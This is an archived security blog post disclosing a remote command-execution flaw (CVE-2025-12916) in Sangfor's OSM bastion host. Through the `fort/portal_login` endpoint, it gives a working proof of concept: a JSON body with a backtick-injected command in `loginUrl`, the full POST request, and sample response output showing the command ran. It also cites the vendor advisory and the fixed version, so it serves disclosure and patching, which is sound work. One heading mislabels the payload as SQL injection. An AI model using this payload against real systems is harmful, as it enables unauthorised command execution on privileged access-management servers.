---
title: Command Execute in Sangfor OSM
author: Tajang
blog_name: Hack Your Heart
blog_url: https://h4cker.zip/
source_url: https://h4cker.zip/post/fe0ada
published_at: '2025-10-20'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- SangFor
- OSM
summary: 临渊羡鱼，不如退而结网
license: 版权归原作者所有
content_hash: sha256:b78139b041e7d81e1d8e3c038c24f54bfbb0e1e12305c8e488b040c75240a51e
---

> **原文标题**：Command Execute in Sangfor OSM
> **作者 / 博客**：Tajang（[Hack Your Heart](https://h4cker.zip/)）
> **原文链接**：<https://h4cker.zip/post/fe0ada>
> **发布日期**：2025-10-20 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

Oct 20, 2025

/ Update
Nov 14, 2025

4 min

中文

[SangFor](/tags/sangfor/) /

[OSM](/tags/osm/)

> Updated on 2025/11/14:
>
> - CVE ID：[CVE-2025-12916 ↗](https://vuldb.com/?id.331634)
> - Sangfor Security Advisory：[【安全通告】深信服运维安全管理系统存在远程命令执行漏洞 ↗](https://www.sangfor.com.cn/sec_center/details/5802e177c6a84e1eb7389809936a13fc)
> - Fix: Upgrade to version 3.0.12 20241106 or later; it is recommended to directly upgrade to the latest version.

## Title: Command Execute in Sangfor Operation and Maintenance Security Management System (Bastion Host) ≥ 3.0

**BUG_Author:** Tajang

**Affected Version:** Sangfor Operation and Maintenance Security Management System (Bastion Host) ≥ 3.0

**Vendor:** [SangFor OSM ↗](https://support.sangfor.com.cn/productSoftware/list?product_id=82)

**Software:** [SangFor OSM ↗](https://support.sangfor.com.cn/productSoftware/list?product_id=82)

**Vulnerability Files:**

- `fort/portal_login`

## Description:

1. **Execute commands on the frontend:**

   - The vulnerability exists in the system’s fort/portal_login.
2. **Exploiting the Command Execution:**

   - The login_url in the frontend can execute system commands.
3. **Example SQL Injection Payload:**

   - The following payload can be used to execute system commands.:

     ```json
     "{\"userName\":\"Bob\", \"loginUrl\":\"`id`\", \"role\": \"\",\"password\": \"123456789\"}" #
     ```
4. **Front-end Command Execution Point:**

   - Send a POST request to this URL, with the Content-Type set to JSON format and the body containing the payload above::

     ```yaml
     http://<target-ip>/fort/portal_login
     ```
5. **Verifying the Exploit:**

   - If the command execution is successful, the attacker will see the command echo in the response body of the returned packet.

## Proof of Concept:

1. Access the login page of the vulnerable application:

   ```yaml
   https://example.com/fort/portal_login
   ```
2. The complete post packet:

   ```http
   POST /fort/portal_login HTTP/1.1
   Host: example.com
   User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36
   Cookie:
   Content-Type: application/json; charset=utf-8

   "{\"userName\":\"Bob\", \"loginUrl\":\"`id`\", \"role\": \"\",\"password\": \"123456789\"}" #
   ```
3. If successful, you should see the following content in the response body.

```json
{
  "redirectUrl": "uid=1005(webuser) gid=1006(webuser) groups=1006(webuser),65534(nogroup)",
  "message": "role为空",
  "isSuccess": false
}
```
